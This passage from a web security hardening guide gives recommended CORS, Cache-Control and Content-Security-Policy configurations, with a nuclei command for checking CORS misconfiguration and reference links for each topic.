* 🚩 Never take the value of the request header [Origin](https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS#origin) to add it into the response header [Access-Control-Allow-Origin](https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS#access-control-allow-origin) (mirroring), see [here](https://portswigger.net/web-security/cors#server-generated-acao-header-from-client-specified-origin-header) for an explanation of the source of this recommendation. Indeed, always use a list of allowed origins when only a restricted collection of origins is expected to call your endpoints.

### Contexts

#### Public without authentication

💬 Context:

Your endpoints are expected to be consumed, by a browser, from any origins without any authentication.

💻 Configuration proposal:

```text
Access-Control-Allow-Origin: *
Access-Control-Max-Age: 3600
Access-Control-Allow-Credentials: false
```

#### Public with authentication

💬 Context:

Your endpoints are expected to be consumed, by a browser, from any origins with authentication.

🚩 The value `*`, for the response header `Access-Control-Allow-Origin`, cannot be used when the response header `Access-Control-Allow-Credentials` is allowed (`true`). Indeed, the browser raises the following error (tested on Chrome 118.x):

```text
The value of the 'Access-Control-Allow-Origin' header in the response must not be 
the wildcard '*' when the request's credentials mode is 'include'.
```

📖 It is explicitly mentioned, into the [Mozilla MDN](https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS#simple_requests) documentation, as the following:

```text
When responding to a "credentialed request" request, the server must specify an origin in the value 
of the Access-Control-Allow-Origin header, instead of specifying the "*" wildcard.
```

Therefore, refer to the [restricted with authentication](#restricted-with-authentication) case for the configuration to use.

#### Restricted without authentication

💬 Context:

Your endpoints are expected to be consumed, by a browser, from a specific collection of origins without any authentication.

💻 Configuration proposal:

* If the value of the request header [Origin](https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS#origin) is present into the **list of allowed Origins** then:

```text
Access-Control-Allow-Origin: [Value_Taken_From_The_List_Of_Allowed_Origins]
Access-Control-Max-Age: 10
Access-Control-Allow-Credentials: false
```

* Otherwise return an HTTP 403 **without any [CORS related HTTP response headers](https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS#the_http_response_headers)**.

#### Restricted with authentication

💬 Context:

Your endpoints are expected to be consumed, by a browser, from a specific collection of origins with authentication.

💻 Configuration proposal:

* If the value of the request header [Origin](https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS#origin) is present into the **list of allowed Origins** then:

```text
Access-Control-Allow-Origin: [Value_Taken_From_The_List_Of_Allowed_Origins]
Access-Control-Max-Age: 10
Access-Control-Allow-Credentials: true
```

* Otherwise return an HTTP 403 **without any [CORS related HTTP response headers](https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS#the_http_response_headers)**.

### Test CORS configuration

The tool [nuclei](https://github.com/projectdiscovery/nuclei) can be used, via the template named [cors-misconfig](https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/cors-misconfig.yaml), to test a CORS configuration.

💻 Command to use:

```bash
$ nuclei -silent -template-id cors-misconfig -u https://domain.com
[cors-misconfig:arbitrary-origin] [http] [info] https://domain.com [...]
```

### References

* <https://portswigger.net/web-security/cors>
* <https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS>
* <https://jub0bs.com/posts/2023-02-08-fearless-cors/>
* <https://enable-cors.org/>
* <https://developer.mozilla.org/en-US/docs/Glossary/Origin>
* <https://cwe.mitre.org/data/definitions/942.html>
* <https://cwe.mitre.org/data/definitions/346.html>
* <https://wstg.owasp.org/latest/15-Client-side/07-Cross_Origin_Resource_Sharing/>
* <https://pkg.go.dev/github.com/jub0bs/cors>

## Prevent information disclosure via the browser local cached files

This section describes why it is important to specify a **caching policy**, via the [Cache-Control](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Cache-Control) HTTP response header, when sensitive information is managed by a web-based application.

### Context

💬 The application allows a user to access to documents containing information, considered sensitive, from a confidentiality perspective.

Let's assume that the application returns the following HTTP response to a request, in which, no caching policy is defined:

```text
HTTP/1.1 200 OK
accept-ranges: bytes
content-length: 433994
content-type: application/pdf
date: Sat, 30 Mar 2024 10:06:34 GMT
server: LiteSpeed
```

So, the browser will store a copy of the file (here a PDF one) into its cache storage for a certain amount of time.

🚩 **Consequence:** Any application running on the user's computer, will be able to access to the file (at least if executed as the user identity or an administrator one) causing an exposure of the resource to non-expected entities.

📺 This [demonstration video](assets/misc/demo_information_disclosure_via_browser_file_caching.mp4) shows an example, of such information disclosure, via a file cached by the browser.

### Configuration proposal

💻 To prevent such issue, the following **caching policy** can be specified:

```text
Cache-Control: no-store, max-age=0
```

👀 Where:

* `no-store`: Is used to indicate that the response may not be stored in any cache.
* `max-age=0`: Is used to force the expiration of any cached version of the resources associated with the response.

💡 The HTTP response header [Clear-Site-Data](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Clear-Site-Data) can also be leveraged, in addition, to instruct the browser to remove any cached data related to the application.

### Other vulnerabilities related to caching

📖 An excellent research and course content, about [web cache poisoning](https://portswigger.net/web-security/web-cache-poisoning), is provided by the [PortSwigger team](https://portswigger.net/).

### References

* <https://redbot.org>
* <https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Cache-Control>
* <https://developer.mozilla.org/en-US/docs/Web/HTTP/Caching>
* <https://caniuse.com/mdn-http_headers_cache-control>
* <https://cwe.mitre.org/data/definitions/525.html>
* <https://cwe.mitre.org/data/definitions/524.html>
* <https://wstg.owasp.org/latest/08-Authentication/05-Browser_Cache_Weaknesses/>
* <https://portswigger.net/kb/issues/00700100_cacheable-https-response>
* <https://portswigger.net/web-security/web-cache-poisoning>
* <https://portswigger.net/web-security/web-cache-deception>
* <https://portswigger.net/research/gotta-cache-em-all>

## Prevent CSP bypasses

> 💡 This [online tool](https://cspbypass.com/) can be used to identify existing bypasses for a CSP policy.

This section describes some points, to keep in mind, during the creation of a [Content-Security-Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP) (called **CSP**) policy to prevent introducing bypasses.

🚩 Not every **[directive](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy#directives)** falls back to the **[default-src](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/default-src)** directive when it is not specified in the CSP policy.

### Directive form-action

👀 It is the case for the **[form-action](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/form-action)** directive. Therefore, an html form can be used to bypass the CSP in place when the `form-action` is not defined.

📺 This [demonstration video](assets/misc/demo_csp_bypass_due_to_no_form_action_directive.mp4) shows an example.

💡 Therefore, ensure to always specify the `form-action` directive in a CSP policy to at least, the `'self'` value, to allow forms only on the current domain.

### Directive frame-ancestors

👀 It is the case for the **[frame-ancestors](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/frame-ancestors)** directive. Therefore, IF it is not defined **AND** IF the header [X-Frame-Options](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/X-Frame-Options) is not/incorrectly specified then the current domain can be embedded into a frame.

📺 This [demonstration video](assets/misc/demo_csp_bypass_due_to_no_frame_ancestors_directive.mp4) shows an example.

💡 Therefore, ensure to always specify the `frame-ancestors` directive in a CSP policy to at least, the `'none'` value, to deny the current domain to be "framed".

### Directive base-uri

👀 It is the case for the **[base-uri](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/base-uri)** directive.

📺 This [demonstration video](assets/misc/demo_csp_bypass_due_to_no_base_uri_directive.mp4) show an example.

💡 Therefore, ensure to always specify the `base-uri` directive in a CSP policy to at least, the `'self'` value, to only allow the current domain to be specified as the document's base URI via a `<base href="..." />` html tag.

## Support for a large CSP policy

Tests were performed to identify if any limitation was in place, regarding the definition and usage of a large CSP policy. Tests were performed against the following browsers:

* Firefox `132.0.2`.
* Chromium `131.0.6755.0`.
* Edge `131.0.2903.51`.

💡 Based on tests performed, modern browsers support a sufficient size to specify a large CSP policy in case of need.

📊 Technical details can be found [here](https://github.com/oshp/oshp-tracking/discussions/29) ([backup copy](assets/misc/backup_discussions_29.pdf)).
